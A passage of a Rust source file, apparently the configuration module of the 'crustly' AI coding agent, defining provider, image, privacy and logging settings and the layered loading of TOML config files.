    #[serde(default)]
    pub ui: UiConfig,

    /// Which files besides the user's own set what.
    #[serde(skip)]
    pub origin: Origin,

    /// Model routing by request complexity
    #[serde(default)]
    pub router: RouterConfig,

    /// Fallback provider
    #[serde(default)]
    pub fallback: FallbackConfig,

    /// Images attached to messages
    #[serde(default)]
    pub attachments: AttachmentsConfig,

    /// What may leave this machine
    #[serde(default)]
    pub privacy: PrivacyConfig,
}

/// What a provider or model section says about images.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
pub struct ImageSettings {
    /// Whether the model reads images. Omit to detect it, or to be asked.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub vision: Option<bool>,

    /// Fixed cost of an image in tokens, for models that use one. Omit to
    /// estimate it from the image's size.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub image_tokens: Option<u32>,
}

/// Whether the attachments view draws images.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ImagePreview {
    /// As well as the terminal can.
    #[default]
    Auto,
    /// Their details only.
    Off,
}

/// Images attached to messages (docs/guides/IMAGES_GUIDE.md).
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(default)]
pub struct AttachmentsConfig {
    /// Images one message can hold, from 1 to 20.
    pub max_images_per_message: usize,
    pub preview: ImagePreview,
}

impl Default for AttachmentsConfig {
    fn default() -> Self {
        Self {
            max_images_per_message: 5,
            preview: ImagePreview::Auto,
        }
    }
}

impl AttachmentsConfig {
    /// `max_images_per_message` within what a request can carry.
    pub fn images_per_message(&self) -> usize {
        self.max_images_per_message
            .clamp(1, crate::llm::agent::images::MAX_IMAGES_PER_REQUEST)
    }
}

/// What may leave this machine.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct PrivacyConfig {
    /// Images may be sent to remote providers. Local models always can
    /// receive them. A repository's configuration can only refuse.
    pub allow_images: bool,
}

/// Debug configuration options
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct DebugConfig {
    /// Enable LSP debug logging
    #[serde(default)]
    pub debug_lsp: bool,

    /// Enable profiling
    #[serde(default)]
    pub profiling: bool,
}

/// LLM Provider configurations
#[derive(Debug, Clone, Serialize, Deserialize, Default)]
pub struct ProviderConfigs {
    /// Anthropic configuration
    #[serde(default)]
    pub anthropic: Option<ProviderConfig>,

    /// OpenAI configuration
    #[serde(default)]
    pub openai: Option<ProviderConfig>,

    /// Qwen/DashScope configuration
    #[serde(default)]
    pub qwen: Option<QwenProviderConfig>,

    /// Google Gemini configuration
    #[serde(default)]
    pub gemini: Option<ProviderConfig>,

    /// AWS Bedrock configuration
    #[serde(default)]
    pub bedrock: Option<ProviderConfig>,

    /// Azure OpenAI configuration
    #[serde(default)]
    pub azure: Option<ProviderConfig>,

    /// VertexAI configuration
    #[serde(default)]
    pub vertex: Option<ProviderConfig>,

    /// Native Ollama configuration (via `ollama-rs`, `/api/chat`). Distinct
    /// from `providers.openai.base_url` pointed at Ollama's OpenAI-compatible
    /// `/v1` shim - both can be configured, this one unlocks keep_alive,
    /// num_ctx and runtime performance metrics.
    #[serde(default)]
    pub ollama: Option<OllamaProviderConfig>,

    /// In-process llama.cpp configuration (via `llama-cpp-2`, requires the
    /// crate's `llama-cpp` build feature). Loads a local `.gguf` file
    /// directly into the `crustly` process - no external server, unlike
    /// every other local-inference path above. See
    /// `docs/plans/llama-cpp-integration.md`.
    #[serde(default)]
    pub llama_cpp: Option<LlamaCppProviderConfig>,

    /// Named OpenAI-compatible endpoints (`[providers.openai_compatible.<name>]`),
    /// e.g. a local Strata server next to a cloud `[providers.openai]`.
    #[serde(default, skip_serializing_if = "std::collections::BTreeMap::is_empty")]
    pub openai_compatible: std::collections::BTreeMap<String, OpenAICompatibleConfig>,

    /// The main provider, by name: a built-in (`openai`, `ollama`...) or an
    /// `openai_compatible` instance. Unset: the first configured provider in
    /// the priority order of `create_provider`.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub primary: Option<String>,

    /// Where each provider's key came from (environment, keyring or config
    /// file), filled when the config is loaded. Never serialized and
    /// never holds a key.
    #[serde(skip)]
    pub key_sources: std::collections::BTreeMap<String, KeyProvenance>,

    /// `api_key` written in `[providers.openai]` when an environment
    /// variable or keyring entry took precedence over it. Kept so the key
    /// meant for a custom `base_url` can still be sent there when the other
    /// key is withheld (plain HTTP to another machine). Never serialized.
    #[serde(skip)]
    pub openai_config_file_key: Option<String>,
}

impl ProviderConfigs {
    /// The section of a built-in provider that uses [`ProviderConfig`].
    fn builtin_section(&mut self, name: &str) -> Option<&mut Option<ProviderConfig>> {
        match name {
            "anthropic" => Some(&mut self.anthropic),
            "openai" => Some(&mut self.openai),
            "gemini" => Some(&mut self.gemini),
            "azure" => Some(&mut self.azure),
            "bedrock" => Some(&mut self.bedrock),
            "vertex" => Some(&mut self.vertex),
            _ => None,
        }
    }

    /// Point the provider that `create_provider` will actually select at `model`,
    /// overriding its `default_model` for this run only (nothing is written back
    /// to config.toml).
    ///
    /// Backs `--model`. The predicates below mirror `create_provider`'s selection
    /// order (Qwen, then Ollama, then OpenAI, then Gemini, then Anthropic) and its
    /// enablement rules exactly. They must stay in step: if the override landed on a provider
    /// the factory does not pick, `--model` would silently do nothing while
    /// reporting success - the user would think they were testing one model while
    /// running another.
    ///
    /// Returns the name of the provider that took the override, or `None` if no
    /// provider is enabled and configured to take it.
    pub fn override_default_model(&mut self, model: &str) -> Option<String> {
        // `[providers] primary` naming an instance, then the first enabled
        // instance: the same order as `create_provider`.
        let instance = match self.primary.as_deref() {
            // Named as `create_named_provider` reads it: trimmed, with or
            // without the `openai_compatible.` prefix.
            Some(primary) => {
                let primary = primary.trim();
                let primary = primary
                    .strip_prefix("openai_compatible.")
                    .unwrap_or(primary);
                self.openai_compatible
                    .contains_key(primary)
                    .then(|| primary.to_string())
            }
            None => self
                .openai_compatible
                .iter()
                .find(|(_, cfg)| cfg.enabled)
                .map(|(name, _)| name.clone()),
        };
        if let Some(name) = instance {
            if let Some(cfg) = self.openai_compatible.get_mut(&name) {
                cfg.default_model = Some(model.to_string());
                return Some(name);
            }
        }
        if let Some(primary) = self.primary.clone() {
            let key = primary.trim().to_ascii_lowercase().replace('-', "_");
            let slot = match key.as_str() {
                "openai" => self.openai.as_mut(),
                "anthropic" => self.anthropic.as_mut(),
                "gemini" => self.gemini.as_mut(),
                "azure" => self.azure.as_mut(),
                "qwen" => {
                    return self.qwen.as_mut().map(|q| {
                        q.default_model = Some(model.to_string());
                        "qwen".to_string()
                    })
                }
                "ollama" => {
                    return self.ollama.as_mut().map(|o| {
                        o.default_model = Some(model.to_string());
                        "ollama".to_string()
                    })
                }
                _ => None,
            };
            if let Some(cfg) = slot {
                cfg.default_model = Some(model.to_string());
                return Some(key);
            }
        }
        self.override_builtin_default_model(model)
            .map(str::to_string)
    }

    fn override_builtin_default_model(&mut self, model: &str) -> Option<&'static str> {
        if let Some(qwen) = self.qwen.as_mut() {
            if qwen.enabled && (qwen.base_url.is_some() || qwen.api_key.is_some()) {
                qwen.default_model = Some(model.to_string());
                return Some("qwen");
            }
        }
        if let Some(ollama) = self.ollama.as_mut() {
            if ollama.enabled {
                ollama.default_model = Some(model.to_string());
                return Some("ollama");
            }
        }
        if let Some(openai) = self.openai.as_mut() {
            if openai.enabled && (openai.base_url.is_some() || openai.api_key.is_some()) {
                openai.default_model = Some(model.to_string());
                return Some("openai");
            }
        }
        if let Some(gemini) = self.gemini.as_mut() {
            if gemini.enabled && gemini.api_key.is_some() {
                gemini.default_model = Some(model.to_string());
                return Some("gemini");
            }
        }
        if let Some(anthropic) = self.anthropic.as_mut() {
            if anthropic.enabled {
                anthropic.default_model = Some(model.to_string());
                return Some("anthropic");
            }
        }
        None
    }

    /// Resolve where local `.gguf` model files live: `providers.llama_cpp.models_dir`
    /// if set, otherwise `<cache_dir>/crustly/models` - shared by the CLI's
    /// `llama-cpp` subcommand and the TUI's model picker dialog so both agree
    /// on the same default without duplicating the fallback logic.
    pub fn llama_cpp_models_dir(&self) -> std::path::PathBuf {
        self.llama_cpp
            .as_ref()
            .and_then(|c| c.models_dir.clone())
            .unwrap_or_else(|| {
                dirs::cache_dir()
                    .unwrap_or_else(|| std::path::PathBuf::from("."))
                    .join("crustly")
                    .join("models")
            })
    }

    /// `providers.llama_cpp.extra_model_paths`, or empty if unconfigured -
    /// shared by the CLI and TUI so both scan the same extra directories
    /// without duplicating the resolution.
    pub fn llama_cpp_extra_model_paths(&self) -> Vec<std::path::PathBuf> {
        self.llama_cpp
            .as_ref()
            .map(|c| c.extra_model_paths.clone())
            .unwrap_or_default()
    }

    /// Ollama's models directory, only when
    /// `providers.llama_cpp.scan_ollama_models` opted in - `None`
    /// otherwise, and `None` (not a guess) if `$OLLAMA_MODELS` is unset
    /// and the home directory can't be resolved either. See
    /// `LlamaCppProviderConfig::scan_ollama_models`'s doc comment for why
    /// this is independent of the `ollama` Cargo feature.
    pub fn llama_cpp_ollama_models_dir(&self) -> Option<std::path::PathBuf> {
        let opted_in = self
            .llama_cpp
            .as_ref()
            .map(|c| c.scan_ollama_models)
            .unwrap_or(false);
        if !opted_in {
            return None;
        }
        if let Ok(dir) = std::env::var("OLLAMA_MODELS") {
            if !dir.is_empty() {
                return Some(std::path::PathBuf::from(dir));
            }
        }
        dirs::home_dir().map(|h| h.join(".ollama").join("models"))
    }
}

/// Individual provider configuration
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ProviderConfig {
    /// Provider enabled
    #[serde(default = "default_enabled")]
    pub enabled: bool,

    /// API key (will be loaded from env or secrets)
    #[serde(skip_serializing_if = "Option::is_none")]
    pub api_key: Option<String>,

    /// API base URL override
    #[serde(skip_serializing_if = "Option::is_none")]
    pub base_url: Option<String>,

    /// Default model to use
    #[serde(skip_serializing_if = "Option::is_none")]
    pub default_model: Option<String>,

    /// `vision` and `image_tokens`, about the images of a message.
    #[serde(flatten)]
    pub images: ImageSettings,
}

impl ProviderConfig {
    /// An enabled section with nothing set: what a key or base URL found
    /// outside the config files creates.
    pub fn enabled_empty() -> Self {
        Self {
            enabled: true,
            api_key: None,
            base_url: None,
            default_model: None,
            images: ImageSettings::default(),
        }
    }
}

/// Qwen-specific provider configuration
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct QwenProviderConfig {
    /// Provider enabled
    #[serde(default = "default_enabled")]
    pub enabled: bool,

    /// API key (for DashScope cloud)
    #[serde(skip_serializing_if = "Option::is_none")]
    pub api_key: Option<String>,

    /// API base URL override
    #[serde(skip_serializing_if = "Option::is_none")]
    pub base_url: Option<String>,

    /// Default model to use
    #[serde(skip_serializing_if = "Option::is_none")]
    pub default_model: Option<String>,

    /// Tool call parser: "hermes" or "openai" (default: hermes for local, openai for cloud)
    #[serde(skip_serializing_if = "Option::is_none")]
    pub tool_parser: Option<String>,

    /// Enable Qwen3 thinking mode
    #[serde(default)]
    pub enable_thinking: bool,

    /// Thinking budget tokens (optional)
    #[serde(skip_serializing_if = "Option::is_none")]
    pub thinking_budget: Option<u32>,

    /// DashScope region: "intl" (Singapore) or "cn" (Beijing)
    #[serde(skip_serializing_if = "Option::is_none")]
    pub region: Option<String>,

    /// Nucleus sampling override (0.0-1.0). Qwen recommends 0.8 for
    /// Qwen2.5/Coder and Qwen3 (non-thinking), 0.95 for Qwen3 thinking mode;
    /// crustly applies those automatically when this is unset.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub top_p: Option<f32>,

    /// Top-k sampling override. Qwen recommends 20 for Qwen3; not applicable
    /// to Qwen2.5. Only sent to local deployments (vLLM/LM Studio), never to
    /// DashScope, unless explicitly set here.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub top_k: Option<u32>,

    /// Repetition penalty override. Qwen recommends 1.05 for Qwen2.5/Coder
    /// to counter vLLM's default sampling being prone to repetition; not
    /// recommended for Qwen3. Only sent to local deployments unless
    /// explicitly set here.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub repetition_penalty: Option<f32>,

    /// `vision` and `image_tokens`, about the images of a message.
    #[serde(flatten)]
    pub images: ImageSettings,
}

impl Default for QwenProviderConfig {
    /// Hand-written rather than derived so `enabled` agrees with serde's
    /// `default_enabled` (true). A derived `Default` would say `false` and quietly
    /// disagree with what deserializing an empty `[providers.qwen]` produces.
    fn default() -> Self {
        Self {
            enabled: default_enabled(),
            api_key: None,
            base_url: None,
            default_model: None,
            tool_parser: None,
            enable_thinking: false,
            thinking_budget: None,
            region: None,
            // `None` is meaningful, not merely empty: crustly applies model-aware
            // sampling defaults when these are unset. Pinning concrete numbers
            // here would silently override that per-model tuning.
            top_p: None,
            top_k: None,
            repetition_penalty: None,
            images: ImageSettings::default(),
        }
    }
}

/// Native Ollama provider configuration (`/api/chat`, via `ollama-rs`).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct OllamaProviderConfig {
    /// Provider enabled
    #[serde(default = "default_enabled")]
    pub enabled: bool,

    /// Ollama host, e.g. "http://localhost:11434"
    #[serde(default = "default_ollama_host")]
    pub host: String,

    /// Default model to use (e.g. "qwen2.5-coder:7b")
    #[serde(skip_serializing_if = "Option::is_none")]
    pub default_model: Option<String>,

    /// How long to keep the model loaded in memory: "-1" (indefinitely),
    /// "0" (unload immediately), or a duration like "5m"/"30s"/"2h".
    #[serde(skip_serializing_if = "Option::is_none")]
    pub keep_alive: Option<String>,

    /// Context window size (num_ctx) to request from the model.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub num_ctx: Option<u32>,

    /// Sampling defaults. Ollama otherwise applies its own generic ones
    /// (temperature 0.8, top_p 0.9, top_k 40), which are rarely what a specific
    /// model was tuned for - e.g. Ornith-1.0 documents 0.6 / 0.95 / 20.
    ///
    /// These apply to EVERY Ollama model unless overridden per-model in
    /// `models` below. They are the fallback; a matching `[models."<name>"]`
    /// entry wins field-by-field.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub temperature: Option<f32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub top_p: Option<f32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub top_k: Option<u32>,

    /// Per-model overrides, keyed by exact model name (e.g. "ornith:9b").
    ///
    /// Different Ollama models want different sampling/context - tuning one
    /// globally silently degrades the others. Any field set here overrides the
    /// provider-level fallback above for that model only; unset fields fall
    /// back. Configured as `[providers.ollama.models."ornith:9b"]` tables.
    #[serde(default, skip_serializing_if = "std::collections::HashMap::is_empty")]
    pub models: std::collections::HashMap<String, OllamaModelConfig>,

    /// Provider-level default for Ollama's `think` parameter; a matching
    /// per-model `think` (below) wins. See `OllamaModelConfig::think`.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub think: Option<ThinkSetting>,

    /// `vision` and `image_tokens`, about the images of a message.
    #[serde(flatten)]
    pub images: ImageSettings,
}

/// Per-model Ollama overrides. Every field is optional; an unset field falls
/// back to the provider-level `OllamaProviderConfig` value.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct OllamaModelConfig {
    #[serde(skip_serializing_if = "Option::is_none")]
    pub temperature: Option<f32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub top_p: Option<f32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub top_k: Option<u32>,
    /// Context window (`num_ctx`) to request for THIS model.
    ///
    /// This is both what Crustly asks Ollama to allocate AND what its context
    /// compaction budgets against (the provider's `context_window` resolves
    /// through the same per-model value), so the two can never drift. Set it to
    /// a value the model actually supports: too large and Ollama clamps it to
    /// the model's trained maximum, leaving compaction budgeting against a
    /// window the model doesn't really have; too small needlessly truncates
    /// available context. When unset, the provider-level `num_ctx` (or the
    /// built-in default) applies.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub num_ctx: Option<u32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub keep_alive: Option<String>,
    /// Thinking/reasoning control for THIS model, sent as Ollama's native
    /// `think` parameter: `think = false` disables the reasoning channel
    /// entirely, `true` enables it, and `"low"`/`"medium"`/`"high"` set an
    /// effort level (model-dependent).
    ///
    /// This exists because some reasoning models (gemma4 was the observed
    /// case) spiral: they burn minutes and thousands of tokens in the
    /// thinking channel and end the turn without ever emitting the tool
    /// call or answer they were reasoning about. `think = false` makes such
    /// a model put its output in the visible content instead. Unset means
    /// no `think` parameter is sent and the model uses its own default.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub think: Option<ThinkSetting>,

    /// `vision` and `image_tokens`, about the images of a message.
    #[serde(flatten)]
    pub images: ImageSettings,
}

/// Thinking control value: a bool (`think = false`) or an effort level
/// string (`think = "low"`). Mirrors what Ollama's `think` parameter
/// accepts on the wire.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(untagged)]
pub enum ThinkSetting {
    Enabled(bool),
    Level(String),
}

impl ThinkSetting {
    /// Canonical string form, consumed by the Ollama provider's parser
    /// ("true"/"false"/"low"/"medium"/"high").
    pub fn as_str(&self) -> &str {
        match self {
            ThinkSetting::Enabled(true) => "true",
            ThinkSetting::Enabled(false) => "false",
            ThinkSetting::Level(s) => s.as_str(),
        }
    }
}

/// In-process `llama.cpp` provider configuration (`feature = "llama-cpp"`).
///
/// Unlike `OllamaProviderConfig`, this binds to exactly one loaded `.gguf`
/// file per provider instance - there is no server-side model registry to
/// resolve a name against, so `model_path` (not a model name) is the
/// required field. See `docs/plans/llama-cpp-integration.md` §5.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LlamaCppProviderConfig {
    /// Provider enabled
    #[serde(default = "default_enabled")]
    pub enabled: bool,

    /// Path to a local `.gguf` model file. Required - unlike Ollama, there
    /// is no name-based model registry to resolve against.
    pub model_path: std::path::PathBuf,

    /// Display name for the model (defaults to `model_path`'s file stem,
    /// e.g. "qwen2.5-coder-7b-instruct-q4_k_m", when unset).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub display_name: Option<String>,

    /// Context window size, fixed for the life of the loaded context -
    /// unlike Ollama's per-request `num_ctx`, changing this requires a
    /// model reload (see `LlamaCppProvider`'s model-swap cost).
    #[serde(default = "default_llama_cpp_n_ctx")]
    pub n_ctx: u32,

    /// Number of model layers to offload to GPU. 0 = CPU only (default,
    /// always buildable). Ignored (logged once) if the binary was not built
    /// with a GPU feature (`llama-cpp-cuda`/`-metal`/`-vulkan`/...).
    #[serde(default)]
    pub n_gpu_layers: u32,

    /// CPU thread count for decode. Defaults to the number of physical
    /// cores if unset.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub n_threads: Option<u32>,

    /// Optional chat-template override (raw template string). When unset,
    /// the model's own embedded GGUF chat template is used if present.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub chat_template: Option<String>,

    /// Sampling defaults - a local model rarely behaves well on generic
    /// defaults, same rationale as `OllamaProviderConfig`'s equivalents.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub temperature: Option<f32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub top_p: Option<f32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub top_k: Option<u32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub repeat_penalty: Option<f32>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub seed: Option<u32>,

    /// Auto-unload the model after this many idle seconds. Unset = never.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub idle_unload_secs: Option<u64>,

    /// Directory scanned/used by the `crustly llama-cpp` model-management
    /// commands for listing and downloading `.gguf` files. Defaults to a
    /// platform cache dir (e.g. `~/.cache/crustly/models` on Linux) when
    /// unset.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub models_dir: Option<std::path::PathBuf>,

    /// Extra directories the `llama-cpp` model-management commands also
    /// scan for `.gguf` files, beyond `models_dir`. Empty by default -
    /// see `docs/plans/gguf-management.md` Phase M3.
    #[serde(default)]
    pub extra_model_paths: Vec<std::path::PathBuf>,

    /// Also discover models Ollama has already pulled, by reading its
    /// manifest tree (`$OLLAMA_MODELS` or `~/.ollama/models`) rather than
    /// guessing blob names - not a raw blob-store scan. `false` by
    /// default: this is an explicit opt-in, independent of whether this
    /// build was compiled with the `ollama` Cargo feature (that feature
    /// only governs talking to an Ollama *server*; whether an Ollama
    /// *daemon* left models on disk is unrelated) - see Phase M3's
    /// correction in `docs/plans/gguf-management.md`.
    #[serde(default)]
    pub scan_ollama_models: bool,
}

impl Default for LlamaCppProviderConfig {
    fn default() -> Self {
        Self {
            enabled: default_enabled(),
            model_path: std::path::PathBuf::new(),
            display_name: None,
            n_ctx: default_llama_cpp_n_ctx(),
            n_gpu_layers: 0,
            n_threads: None,
            chat_template: None,
            temperature: None,
            top_p: None,
            top_k: None,
            repeat_penalty: None,
            seed: None,
            idle_unload_secs: None,
            models_dir: None,
            extra_model_paths: Vec::new(),
            scan_ollama_models: false,
        }
    }
}

fn default_llama_cpp_n_ctx() -> u32 {
    8_192
}

impl Default for OllamaProviderConfig {
    fn default() -> Self {
        Self {
            enabled: default_enabled(),
            host: default_ollama_host(),
            default_model: None,
            keep_alive: None,
            num_ctx: None,
            temperature: None,
            top_p: None,
            top_k: None,
            models: std::collections::HashMap::new(),
            think: None,
            images: ImageSettings::default(),
        }
    }
}

/// The URL for an Ollama address in any form `OLLAMA_HOST` takes for Ollama
/// itself: `127.0.0.1:11435`, `ollama-box`, `:11435` or a URL. Without a scheme
/// the port defaults to 11434. `0.0.0.0`, which a server listens on, is not an
/// address to connect to: it becomes the loopback. `None` if it is no address.
fn ollama_host_url(host: &str) -> Option<String> {
    let host = host.trim().trim_matches(['"', '\'']);
    let (scheme, rest) = match host.split_once("://") {
        Some((_, "")) => return None,
        Some((scheme, rest)) => (Some(scheme), rest),
        None => (None, host),
    };
    let (authority, path) = rest.split_at(rest.find('/').unwrap_or(rest.len()));
    // The last colon starts the port, unless it is inside `[::1]` or `::1`.
    let is_ipv6 = |name: &str| name.parse::<std::net::Ipv6Addr>().is_ok();
    let (name, port) = match authority.rfind(':') {
        _ if is_ipv6(authority) => (authority, ""),
        Some(at) if !authority[at..].contains(']') => (&authority[..at], &authority[at + 1..]),
        _ => (authority, ""),
    };
    let name = match name {
        "" | "0.0.0.0" => "127.0.0.1",
        "::" | "[::]" => "[::1]",
        name if is_ipv6(name) => &format!("[{name}]"),
        name => name,
    };
    let port = match port {
        "" if scheme.is_none() => ":11434".to_string(),
        "" => String::new(),
        port => format!(":{port}"),
    };
    let url = format!("{}://{name}{port}{path}", scheme.unwrap_or("http"));
    let parsed = reqwest::Url::parse(&url).ok()?;
    matches!(parsed.scheme(), "http" | "https").then_some(url)
}

fn default_ollama_host() -> String {
    "http://localhost:11434".to_string()
}

fn default_enabled() -> bool {
    true
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DatabaseConfig {
    /// Path to SQLite database file
    #[serde(default = "default_db_path")]
    pub path: PathBuf,
}

impl Default for DatabaseConfig {
    fn default() -> Self {
        Self {
            path: default_db_path(),
        }
    }
}

fn default_db_path() -> PathBuf {
    dirs::data_local_dir()
        .unwrap_or_else(|| PathBuf::from("."))
        .join("crustly")
        .join("crustly.db")
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct LoggingConfig {
    /// Log level (trace, debug, info, warn, error)
    #[serde(default = "default_log_level")]
    pub level: String,

    /// Log to file
    #[serde(default)]
    pub file: Option<PathBuf>,
}

impl Default for LoggingConfig {
    fn default() -> Self {
        Self {
            level: default_log_level(),
            file: None,
        }
    }
}

fn default_log_level() -> String {
    "info".to_string()
}

impl Default for Config {
    fn default() -> Self {
        Self {
            crabrace: CrabraceConfig::default(),
            database: DatabaseConfig {
                path: default_db_path(),
            },
            logging: LoggingConfig {
                level: default_log_level(),
                file: None,
            },
            debug: DebugConfig::default(),
            providers: ProviderConfigs::default(),
            plan_mode: PlanModeConfig::default(),
            security: SecurityConfig::default(),
            memory: MemoryConfig::default(),
            mcp: McpConfig::default(),
            tool_cache: ToolCacheConfig::default(),
            tools: ToolsConfig::default(),
            agent: AgentConfig::default(),
            verification: VerificationConfig::default(),
            subagents: SubAgentsConfig::default(),
            project_init: ProjectInitConfig::default(),
            repo_map: RepoMapConfig::default(),
            git: GitConfig::default(),
            architect: ArchitectConfig::default(),
            ignored_keys: Vec::new(),
            ui: UiConfig::default(),
            origin: Origin::default(),
            router: RouterConfig::default(),
            fallback: FallbackConfig::default(),
            attachments: AttachmentsConfig::default(),
            privacy: PrivacyConfig::default(),
        }
    }
}

/// Every value of `table`, by its dotted name.
fn keys_set(table: &toml::Table) -> Vec<String> {
    let mut keys = Vec::new();
    for (key, value) in table {
        match value {
            toml::Value::Table(table) => {
                keys.extend(keys_set(table).iter().map(|rest| format!("{key}.{rest}")));
            }
            _ => keys.push(key.clone()),
        }
    }
    keys
}

/// Merge `overlay` into `base` key by key. Nested tables merge recursively;
/// any other overlay value (a scalar or an array) replaces the base value.
fn merge_toml_tables(base: &mut toml::Table, overlay: toml::Table) {
    for (key, value) in overlay {
        match value {
            toml::Value::Table(overlay_table) => match base.get_mut(&key) {
                Some(toml::Value::Table(base_table)) => {
                    merge_toml_tables(base_table, overlay_table)
                }
                _ => {
                    base.insert(key, toml::Value::Table(overlay_table));
                }
            },
            value => {
                base.insert(key, value);
            }
        }
    }
}

impl Config {
    /// Load configuration from default locations
    ///
    /// Priority (lowest to highest):
    /// 1. Default values
    /// 2. System config: ~/.config/crustly/config.toml
    /// 3. Project config: .crustly/config.toml in the current directory or an ancestor
    /// 4. Local config: ./crustly.toml
    /// 5. Environment variables
    ///
    /// Config files are layered key by key (see [`Config::from_layers`]): a
    /// higher-priority file only overrides the keys it actually sets.
    pub fn load() -> Result<Self> {
        tracing::debug!("Loading configuration...");

        let config = Self::from_files(
            &Self::user_config_paths(),
            Self::project_config_path(),
            Self::local_config_path(),
        )?;

        // 4. Apply environment variable overrides
        let config = Self::apply_env_overrides(config)?;

        tracing::debug!("Configuration loaded successfully");
        Ok(config)
    }

    /// Load configuration from a specific file path
    ///
    /// Priority (lowest to highest):
    /// 1. Default values
    /// 2. Custom config file (specified path)
    /// 3. Environment variables
    pub fn load_from_path<P: AsRef<Path>>(path: P) -> Result<Self> {
        let path = path.as_ref();
        tracing::debug!("Loading configuration from custom path: {:?}", path);

        if !path.exists() {
            anyhow::bail!("Config file not found: {:?}", path);
        }
        let mut config = Self::from_layers(&[path.to_path_buf()])?;
        config.origin.only = Some(path.to_path_buf());
        config.origin.files = vec![path.to_path_buf()];

        // Apply environment variable overrides
        let config = Self::apply_env_overrides(config)?;

        tracing::debug!("Configuration loaded successfully from custom path");
        Ok(config)
    }

    /// The user's own file: the first of [`user_config_candidates`] that
    /// exists, else the first one, where a new file goes. Everything that
    /// reads or writes the user's configuration goes through here, so that a
    /// write never creates a second file that hides the one in use.
    pub fn system_config_path() -> Option<PathBuf> {
        let candidates = Self::user_config_paths();
        candidates
            .iter()
            .find(|path| path.exists())
            .or(candidates.first())
            .cloned()
    }

    fn user_config_paths() -> Vec<PathBuf> {
        let dot_config = if cfg!(target_os = "macos") {
            dirs::home_dir().map(|home| home.join(".config"))
        } else {
            None
        };
        user_config_candidates(dirs::config_dir(), dot_config)
    }

    /// The configuration of the files that exist, before the environment:
    /// the first of the user's `candidates`, then the project's file, then
    /// the current directory's (`local`).
    fn from_files(
        candidates: &[PathBuf],
        project: Option<PathBuf>,
        local: PathBuf,
    ) -> Result<Self> {
        let mut user_files = candidates.iter().filter(|path| path.exists());
        let used = user_files.next();
        let mut layers: Vec<PathBuf> = used.cloned().into_iter().collect();
        // The layers after this one come with the repository.
        let trusted = layers.len();
        layers.extend(project);
        // Started from the user's configuration directory, the local file is
        // the user's own, already read.
        if local.exists() && !layers.iter().any(|path| same_file(path, &local)) {
            layers.push(local);
        }
        tracing::debug!("Loading configuration files: {:?}", layers);

        let mut config = Self::from_trusted_layers(&layers, trusted)?;
        if let Some(used) = used {
            for unread in user_files.filter(|u| !layers.iter().any(|path| same_file(path, u))) {
                let warning = format!(
                    "{} is not read: {} is used instead. Keep one of them.",
                    unread.display(),
                    used.display()
                );
                tracing::warn!("{warning}");
                config.ignored_keys.push(warning);
            }
        }
        config.origin.files = layers;
        Ok(config)
    }

    /// Walk up from cwd looking for `.crustly/config.toml` (project-level config).
    pub fn project_config_path() -> Option<PathBuf> {
        let mut dir = std::env::current_dir().ok()?;
        loop {
            let candidate = dir.join(".crustly").join("config.toml");
            if candidate.exists() {
                return Some(candidate);
            }
            if !dir.pop() {
                return None;
            }
        }
    }

    /// Get the local config path: ./crustly.toml
    fn local_config_path() -> PathBuf {
        PathBuf::from("./crustly.toml")
    }

    /// Build a config from TOML files layered in order, lowest priority first.
    ///
    /// The files are merged as TOML tables before deserializing, so a later
    /// file overrides only the keys it sets: tables merge recursively, and any
    /// other value (a scalar or an array) replaces the earlier one. Keys that
    /// no file sets keep their default values.
    ///
    /// Deserializing each file into a full `Config` and keeping the last one
    /// would reset every key the last file leaves out to its default, losing
    /// values set by lower-priority files.
    fn from_layers(paths: &[PathBuf]) -> Result<Self> {
        Self::from_trusted_layers(paths, paths.len())
    }

    /// [`Config::from_layers`] where only the first `trusted` files are the
    /// user's: from the others, what would loosen the user's settings is
    /// dropped (see `project::keep_stricter`), as in `[project_init]` and
    /// `[repo_map]`.
    fn from_trusted_layers(paths: &[PathBuf], trusted: usize) -> Result<Self> {
        if paths.is_empty() {
            return Ok(Self::default());
        }

        let mut merged = toml::Table::new();
        let mut ignored_keys = Vec::new();
        let mut project = std::collections::BTreeMap::new();
        let mut layers = Vec::new();
        for (index, path) in paths.iter().enumerate() {
            let contents = fs::read_to_string(path)
                .with_context(|| format!("Failed to read config file: {:?}", path))?;
            let mut layer: toml::Table = toml::from_str(&contents)
